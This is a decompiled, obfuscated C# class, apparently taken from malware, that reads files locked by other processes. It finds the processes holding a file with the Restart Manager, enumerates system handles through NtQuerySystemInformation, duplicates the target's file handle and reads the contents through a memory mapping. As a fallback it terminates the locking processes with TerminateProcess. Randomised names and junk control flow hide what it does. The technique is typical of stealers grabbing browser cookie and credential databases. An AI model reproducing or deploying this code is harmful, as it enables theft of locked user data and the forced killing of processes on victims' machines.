using System;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Text;
using WbElevation.Helpers;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace BgLgW5NysjaGZjXB8Qf;

internal class FVb5loNCBUi0ayNyF1p
{
	public enum Gt1FhA8fcKMIYohvgjY : uint
	{

	}

	public enum WC1R2v83n9rXst6GdUV
	{

	}

	public enum pIdiZn8rCheiv55hxp8
	{

	}

	public struct PKLjLA80utnrDCeaAu8
	{
		public IntPtr Ndp8oGfxiN;

		public UIntPtr Px68qqX1mA;

		public UIntPtr tas8k98Te7;

		public uint ith8PZbXje;

		public ushort vcC8VitUaM;

		public ushort sOF8eTsucy;

		public uint cIF8wHgI4R;

		public uint WKA8WEMmYU;
	}

	public enum MTD5Gb8D8al1EWtfrhv
	{

	}

	internal static FVb5loNCBUi0ayNyF1p hqe8JdpyuiUF4baa1XG;

	public static string JugNx6lr0G(string P_0, bool P_1 = false)
	{
		byte[] array = gvNNhjiRbp(P_0, P_1);
		int num;
		if (array == null)
		{
			num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_82dddd709066400abe03a0b02fec5ef8 != 0)
			{
				num = 0;
			}
		}
		else
		{
			num = 1;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd == 0)
			{
				num = 1;
			}
		}
		switch (num)
		{
		default:
			return null;
		case 1:
			try
			{
				return (string)mdxiv0pFEHyaB1SGCwq(Encoding.UTF8, array);
			}
			catch
			{
			}
			return null;
		}
	}

	public static byte[] gvNNhjiRbp(string P_0, bool P_1 = false)
	{
		byte[] result;
		try
		{
			result = File.ReadAllBytes(P_0);
		}
		catch (Exception ex)
		{
			if (ex.HResult == -2147024864)
			{
				goto IL_02a0;
			}
			result = null;
			int num = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_004e033a848c4772ac6e7e08b4974318 != 0)
			{
				num = 0;
			}
			switch (num)
			{
			case 0:
				break;
			}
		}
		return result;
		IL_02a0:
		bool flag = false;
		int num2;
		if (!ipYN7CyQXd(P_0, out var array))
		{
			num2 = 17;
			goto IL_0009;
		}
		goto IL_0510;
		IL_0510:
		uint num3 = 0u;
		uint num4 = 0u;
		num2 = 2;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a != 0)
		{
			num2 = 20;
		}
		goto IL_0009;
		IL_0009:
		uint num8 = default(uint);
		PKLjLA80utnrDCeaAu8 pKLjLA80utnrDCeaAu = default(PKLjLA80utnrDCeaAu8);
		IntPtr intPtr = default(IntPtr);
		ulong num6 = default(ulong);
		int num7 = default(int);
		string text = default(string);
		IntPtr intPtr2 = default(IntPtr);
		ulong num5 = default(ulong);
		int[] array3 = default(int[]);
		int num10 = default(int);
		IntPtr hglobal = default(IntPtr);
		byte[] array2 = default(byte[]);
		while (true)
		{
			int num9;
			switch (num2)
			{
			case 20:
				num8 = 3221225476u;
				num2 = 5;
				continue;
			case 8:
				pKLjLA80utnrDCeaAu = Marshal.PtrToStructure<PKLjLA80utnrDCeaAu8>(bnJI0fpvld9KJvr6Qbg(intPtr, (int)(num6 * (uint)num7)));
				if (flag)
				{
					num2 = 6;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0d5dd75b5ee44c77aca560eb33dc532d != 0)
					{
						num2 = 9;
					}
					continue;
				}
				goto case 16;
			case 19:
				intPtr = bnJI0fpvld9KJvr6Qbg(intPtr, 2 * IntPtr.Size);
				num2 = 13;
				continue;
			case 28:
				num6++;
				num2 = 21;
				continue;
			case 27:
				text = bNoNbcn0gO(intPtr2);
				if (text == null)
				{
					dCqNgqf3dq(intPtr2);
					goto case 28;
				}
				goto case 12;
			case 21:
			case 24:
				if (num6 >= num5)
				{
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 != 0)
					{
						num2 = 0;
					}
					continue;
				}
				goto case 8;
			case 25:
				num6 = 0uL;
				num2 = 8;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_08155fd7a61e4e32942ac779c904a78e == 0)
				{
					num2 = 24;
				}
				continue;
			case 3:
				array3 = array;
				num10 = 0;
				num2 = 2;
				continue;
			case 1:
				CHLNF5bwim(array3[num10]);
				num2 = 10;
				continue;
			case 2:
			case 11:
				if (num10 >= array3.Length)
				{
					num2 = 23;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 != 0)
					{
						num2 = 1;
					}
					continue;
				}
				goto case 1;
			default:
				Marshal.FreeHGlobal(hglobal);
				if (array2 == null && P_1)
				{
					num2 = 3;
					continue;
				}
				goto IL_0374;
			case 13:
				array2 = null;
				num9 = 25;
				goto IL_0005;
			case 16:
				if (!array.Contains((int)(uint)pKLjLA80utnrDCeaAu.Px68qqX1mA))
				{
					goto case 28;
				}
				goto case 6;
			case 12:
				if (kYK9W4p9jaNIIJYslqj(text, "\\\\?\\"))
				{
					text = (string)fLfBrfpsyNlx0rYIR31(text, 4);
				}
				if (text == P_0)
				{
					num9 = 7;
					goto IL_0005;
				}
				goto IL_04d6;
			case 17:
				flag = true;
				num2 = 22;
				continue;
			case 10:
				num10++;
				num2 = 11;
				continue;
			case 5:
				num7 = Marshal.SizeOf(jDMgnWpb746VbK0bivs(typeof(PKLjLA80utnrDCeaAu8).TypeHandle));
				intPtr = Marshal.AllocHGlobal(num7);
				do
				{
					num4 = NvaNI1fZx7((MTD5Gb8D8al1EWtfrhv)64, intPtr, num3, out num3);
					if (num4 == num8)
					{
						intPtr = KYOwprpcDhFskYB09DX(intPtr, (IntPtr)num3);
					}
				}
				while (num4 != 0);
				num2 = 13;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd != 0)
				{
					num2 = 15;
				}
				continue;
			case 18:
				if (I6CNT0Cv1b(intPtr2) != (pIdiZn8rCheiv55hxp8)1)
				{
					dCqNgqf3dq(intPtr2);
					goto case 28;
				}
				goto case 27;
			case 7:
				array2 = DZXNvvkDVq(intPtr2);
				num2 = 4;
				continue;
			case 6:
			case 9:
				if (!KXeNcu8UTA((int)(uint)pKLjLA80utnrDCeaAu.Px68qqX1mA, (IntPtr)(long)(ulong)pKLjLA80utnrDCeaAu.tas8k98Te7, out intPtr2))
				{
					num9 = 28;
					goto IL_0005;
				}
				goto case 18;
			case 4:
				dCqNgqf3dq(intPtr2);
				if (array2 != null)
				{
					num2 = 14;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c32a655dd7a34285baf6ce7f51b46e3a == 0)
					{
						num2 = 13;
					}
					continue;
				}
				goto IL_04d6;
			case 26:
				try
				{
					array2 = (byte[])NGkqvupaJvRIuFN0liD(P_0);
				}
				catch
				{
				}
				goto IL_0374;
			case 23:
				num2 = 26;
				continue;
			case 22:
				break;
			case 15:
				{
					hglobal = intPtr;
					num5 = (ulong)vETfr7p7oj0ne1hir2G(Marshal.ReadIntPtr(intPtr));
					num2 = 19;
					continue;
				}
				IL_0374:
				return array2;
				IL_04d6:
				dCqNgqf3dq(intPtr2);
				goto case 28;
				IL_0005:
				num2 = num9;
				continue;
			}
			break;
		}
		goto IL_0510;
	}

	public static bool CHLNF5bwim(int P_0, uint P_1 = 0u)
	{
		int num = 2;
		int num2 = num;
		IntPtr intPtr = default(IntPtr);
		bool result = default(bool);
		while (true)
		{
			switch (num2)
			{
			case 1:
				if (intPtr == IntPtr.Zero)
				{
					return false;
				}
				result = Ae6NR70P5f(intPtr, P_1);
				dCqNgqf3dq(intPtr);
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a == 0)
				{
					num2 = 0;
				}
				break;
			default:
				return result;
			case 2:
				intPtr = KLoNXiOaJX(1u, _0020: false, (uint)P_0);
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 == 0)
				{
					num2 = 1;
				}
				break;
			}
		}
	}

	public static string bNoNbcn0gO(IntPtr P_0)
	{
		uint num = 0u;
		StringBuilder stringBuilder = new StringBuilder(32769);
		int num2 = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 == 0)
		{
			num2 = 1;
		}
		uint num3 = default(uint);
		while (true)
		{
			switch (num2)
			{
			default:
				if (num3 == 0)
				{
					return null;
				}
				return (string)sbumLLplZulmvyvo6aU(stringBuilder, 0, (int)num3);
			case 1:
				num3 = xAXN52LV0R(P_0, stringBuilder, (uint)stringBuilder.Capacity, num);
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 != 0)
				{
					num2 = 0;
				}
				break;
			}
		}
	}

	public static bool KXeNcu8UTA(int P_0, IntPtr P_1, out IntPtr P_2)
	{
		int num = 1;
		IntPtr intPtr = default(IntPtr);
		IntPtr zero = default(IntPtr);
		uint num3 = default(uint);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				switch (num2)
				{
				case 3:
					if (dVDNOsfTeo(intPtr, P_1, yhNN178yNr(), ref zero, 0u, _0020: false, num3))
					{
						num2 = 2;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4cff63ae82de48288c4cb1d60d5cdf5f == 0)
						{
							num2 = 0;
						}
						continue;
					}
					dCqNgqf3dq(intPtr);
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_537680a33edd4eddab2943a270917f4c == 0)
					{
						num2 = 5;
					}
					continue;
				case 4:
					if (intPtr == IntPtr.Zero)
					{
						return false;
					}
					zero = IntPtr.Zero;
					num = 3;
					break;
				default:
					num3 = 2u;
					intPtr = KLoNXiOaJX(64u, _0020: false, (uint)P_0);
					num = 4;
					break;
				case 1:
					P_2 = IntPtr.Zero;
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ed08ec4c29f04d56a359cb000b34bd97 == 0)
					{
						num2 = 0;
					}
					continue;
				case 5:
					return false;
				case 2:
					P_2 = zero;
					dCqNgqf3dq(intPtr);
					return true;
				}
				break;
			}
		}
	}

	public static bool ipYN7CyQXd(string P_0, out int[] P_1)
	{
		int num = 5;
		int num2 = num;
		Guid guid = default(Guid);
		uint num3 = default(uint);
		InternalStructs.RM_PROCESS_INFO[] array = default(InternalStructs.RM_PROCESS_INFO[]);
		uint num4 = default(uint);
		uint num5 = default(uint);
		uint num8 = default(uint);
		uint num6 = default(uint);
		int num7 = default(int);
		while (true)
		{
			Gt1FhA8fcKMIYohvgjY gt1FhA8fcKMIYohvgjY;
			switch (num2)
			{
			case 15:
			{
				string text = guid.ToString();
				if (t91NHjvATw(out num3, 0u, text) != 0)
				{
					return false;
				}
				string[] array2 = new string[1] { P_0 };
				if (Hy4NlMUprx(num3, (uint)array2.Length, array2, 0u, null, 0u, null) != 0)
				{
					goto case 7;
				}
				goto IL_016d;
			}
			case 1:
				return false;
			default:
				P_1 = new int[0];
				return true;
			case 9:
				array = new InternalStructs.RM_PROCESS_INFO[num4];
				num5 = num4;
				num2 = 11;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 != 0)
				{
					num2 = 5;
				}
				continue;
			case 4:
				num8 = 234u;
				num2 = 2;
				continue;
			case 7:
				PHGN65Pd5h(num3);
				return false;
			case 14:
				if (num6 == num4)
				{
					num2 = 8;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d82f76cc7f65446ba4ea176f812ac2c5 == 0)
					{
						num2 = 1;
					}
					continue;
				}
				goto IL_016d;
			case 5:
				P_1 = null;
				num2 = 4;
				continue;
			case 2:
				guid = Guid.NewGuid();
				num2 = 15;
				continue;
			case 6:
				if (e3GN2Pcb19(num3, out num4, ref num5, null, out gt1FhA8fcKMIYohvgjY) == num8)
				{
					num6 = num4;
					num2 = 5;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f557cbc46a0148bd9dea12ef9363f841 == 0)
					{
						num2 = 9;
					}
				}
				else
				{
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_250fd81766384a63b01b35dc39dcca48 == 0)
					{
						num2 = 3;
					}
				}
				continue;
			case 12:
				P_1[num7] = (int)array[num7].Process.dwProcessId;
				num7++;
				break;
			case 8:
				PHGN65Pd5h(num3);
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_097f6095eb29451384d9f57394f0cbbe == 0)
				{
					num2 = 0;
				}
				continue;
			case 3:
				PHGN65Pd5h(num3);
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_535a40a082c54b57bf9d2884a82ecb7a == 0)
				{
					num2 = 0;
				}
				continue;
			case 13:
				num7 = 0;
				num2 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_535a40a082c54b57bf9d2884a82ecb7a == 0)
				{
					num2 = 10;
				}
				continue;
			case 10:
				break;
			case 11:
				{
					if (e3GN2Pcb19(num3, out num4, ref num5, array, out gt1FhA8fcKMIYohvgjY) == 0)
					{
						P_1 = new int[array.Length];
						num2 = 4;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_938cb90b2e4f4c8b886168c43f551b4d == 0)
						{
							num2 = 13;
						}
						continue;
					}
					goto case 14;
				}
				IL_016d:
				num5 = 0u;
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bed5d4f0a03148a6a1267041c003d632 != 0)
				{
					num2 = 6;
				}
				continue;
			}
			if (num7 >= array.Length)
			{
				break;
			}
			num2 = 12;
		}
		PHGN65Pd5h(num3);
		return true;
	}

	public static byte[] DZXNvvkDVq(IntPtr P_0)
	{
		uint num = 2u;
		uint num2 = 4u;
		int num3 = 2;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 != 0)
		{
			num3 = 1;
		}
		IntPtr intPtr2 = default(IntPtr);
		IntPtr intPtr = default(IntPtr);
		byte[] array = default(byte[]);
		ulong num4 = default(ulong);
		while (true)
		{
			switch (num3)
			{
			case 3:
				if (intPtr2 == IntPtr.Zero)
				{
					dCqNgqf3dq(intPtr);
					return null;
				}
				array = new byte[num4];
				qJUrXJp6udVAPGYoFVe(intPtr2, array, 0, (int)num4);
				wZqNmRMQWg(intPtr2);
				dCqNgqf3dq(intPtr);
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6f70d4d093924489abcd666343430d8a == 0)
				{
					num3 = 0;
				}
				break;
			default:
				return array;
			case 4:
				return null;
			case 1:
				dCqNgqf3dq(intPtr);
				num3 = 6;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 != 0)
				{
					num3 = 6;
				}
				break;
			case 2:
				intPtr = AjaNspUPGs(P_0, IntPtr.Zero, num, 0u, 0u, null);
				num3 = 5;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_41e44edf6ce64e0eb8cbad8566262841 == 0)
				{
					num3 = 3;
				}
				break;
			case 6:
				return null;
			case 5:
				if (!ztjnucpH2HPLg4mnJe0(intPtr, IntPtr.Zero))
				{
					if (!JtENakV9D4(P_0, out num4))
					{
						num3 = 1;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_94a30ecfe108445793116c16689f40cf == 0)
						{
							num3 = 1;
						}
					}
					else
					{
						intPtr2 = xNwN9nJ6qC(intPtr, num2, 0u, 0u, (UIntPtr)num4);
						num3 = 3;
					}
				}
				else
				{
					num3 = 2;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0da315849de54ed684f9b65d215cef82 == 0)
					{
						num3 = 4;
					}
				}
				break;
			}
		}
	}

	[DllImport("kernel32.dll", EntryPoint = "MapViewOfFile", SetLastError = true)]
	public static extern IntPtr xNwN9nJ6qC(IntPtr P_0, uint P_1, uint P_2, uint P_3, UIntPtr P_4);

	[DllImport("kernel32.dll", CharSet = CharSet.Ansi, EntryPoint = "CreateFileMappingA", SetLastError = true)]
	public static extern IntPtr AjaNspUPGs(IntPtr P_0, IntPtr P_1, uint P_2, uint P_3, uint P_4, string P_5);

	[DllImport("kernel32.dll", EntryPoint = "GetFileSizeEx", SetLastError = true)]
	public static extern bool JtENakV9D4(IntPtr P_0, out ulong P_1);

	[DllImport("rstrtmgr.dll", CharSet = CharSet.Unicode, EntryPoint = "RmRegisterResources", SetLastError = true)]
	public static extern uint Hy4NlMUprx(uint P_0, uint P_1, string[] P_2, uint P_3, InternalStructs.RM_UNIQUE_PROCESS[] P_4, uint P_5, string[] P_6);

	[DllImport("rstrtmgr.dll", CharSet = CharSet.Unicode, EntryPoint = "RmStartSession", SetLastError = true)]
	public static extern uint t91NHjvATw(out uint P_0, uint P_1, string P_2);

	[DllImport("rstrtmgr.dll", EntryPoint = "RmEndSession", SetLastError = true)]
	public static extern uint PHGN65Pd5h(uint P_0);

	[DllImport("rstrtmgr.dll", EntryPoint = "RmGetList", SetLastError = true)]
	public static extern uint e3GN2Pcb19(uint P_0, out uint P_1, ref uint P_2, [In][Out] InternalStructs.RM_PROCESS_INFO[] P_3, out Gt1FhA8fcKMIYohvgjY P_4);

	[DllImport("kernel32.dll", EntryPoint = "DuplicateHandle", SetLastError = true)]
	public static extern bool dVDNOsfTeo(IntPtr P_0, IntPtr P_1, IntPtr P_2, ref IntPtr P_3, uint P_4, bool P_5, uint P_6);

	[DllImport("kernel32.dll", EntryPoint = "GetCurrentProcess", SetLastError = true)]
	public static extern IntPtr yhNN178yNr();

	[DllImport("kernel32.dll", EntryPoint = "GetCurrentProcessId", SetLastError = true)]
	public static extern uint AaDN4sx0XW();

	[DllImport("kernel32.dll", EntryPoint = "TerminateProcess", SetLastError = true)]
	public static extern bool Ae6NR70P5f(IntPtr P_0, uint P_1);

	[DllImport("kernel32.dll", EntryPoint = "OpenProcess", SetLastError = true)]
	public static extern IntPtr KLoNXiOaJX(uint P_0, bool P_1, uint P_2);

	[DllImport("kernel32.dll", CharSet = CharSet.Unicode, EntryPoint = "GetFinalPathNameByHandleW", SetLastError = true)]
	public static extern uint xAXN52LV0R(IntPtr P_0, [MarshalAs(UnmanagedType.LPWStr)] StringBuilder P_1, uint P_2, uint P_3);

	[DllImport("kernel32.dll", EntryPoint = "UnmapViewOfFile", SetLastError = true)]
	public static extern bool wZqNmRMQWg(IntPtr P_0);

	[DllImport("kernel32.dll", EntryPoint = "CloseHandle", SetLastError = true)]
	public static extern bool dCqNgqf3dq(IntPtr P_0);

	[DllImport("kernel32.dll", EntryPoint = "GetFileType")]
	public static extern pIdiZn8rCheiv55hxp8 I6CNT0Cv1b(IntPtr P_0);

	[DllImport("ntdll.dll", EntryPoint = "NtQuerySystemInformation", SetLastError = true)]
	public static extern uint NvaNI1fZx7(MTD5Gb8D8al1EWtfrhv P_0, IntPtr P_1, uint P_2, out uint P_3);

	public FVb5loNCBUi0ayNyF1p()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
		JpmDX9p2pt68nHNdOhW();
		base._002Ector();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_004e033a848c4772ac6e7e08b4974318 == 0)
		{
			num = 0;
		}
		switch (num)
		{
		case 0:
			break;
		}
	}

	internal static object mdxiv0pFEHyaB1SGCwq(object P_0, object P_1)
	{
		return ((Encoding)P_0).GetString((byte[])P_1);
	}

	internal static bool iIARZQpxuccei1PA9ov()
	{
		return hqe8JdpyuiUF4baa1XG == null;
	}

	internal static FVb5loNCBUi0ayNyF1p ACFRHpphkOBtiA3KuSM()
	{
		return hqe8JdpyuiUF4baa1XG;
	}

	internal static Type jDMgnWpb746VbK0bivs(RuntimeTypeHandle P_0)
	{
		return Type.GetTypeFromHandle(P_0);
	}

	internal static IntPtr KYOwprpcDhFskYB09DX(IntPtr P_0, IntPtr P_1)
	{
		return Marshal.ReAllocHGlobal(P_0, P_1);
	}

	internal static long vETfr7p7oj0ne1hir2G(IntPtr P_0)
	{
		return (long)P_0;
	}

	internal static IntPtr bnJI0fpvld9KJvr6Qbg(IntPtr P_0, int P_1)
	{
		return P_0 + P_1;
	}

	internal static bool kYK9W4p9jaNIIJYslqj(object P_0, object P_1)
	{
		return ((string)P_0).StartsWith((string)P_1);
	}

	internal static object fLfBrfpsyNlx0rYIR31(object P_0, int P_1)
	{
		return ((string)P_0).Substring(P_1);
	}

	internal static object NGkqvupaJvRIuFN0liD(object P_0)
	{
		return File.ReadAllBytes((string)P_0);
	}

	internal static object sbumLLplZulmvyvo6aU(object P_0, int P_1, int P_2)
	{
		return ((StringBuilder)P_0).ToString(P_1, P_2);
	}

	internal static bool ztjnucpH2HPLg4mnJe0(IntPtr P_0, IntPtr P_1)
	{
		return P_0 == P_1;
	}

	internal static void qJUrXJp6udVAPGYoFVe(IntPtr P_0, object P_1, int P_2, int P_3)
	{
		Marshal.Copy(P_0, (byte[])P_1, P_2, P_3);
	}

	internal static void JpmDX9p2pt68nHNdOhW()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}
}
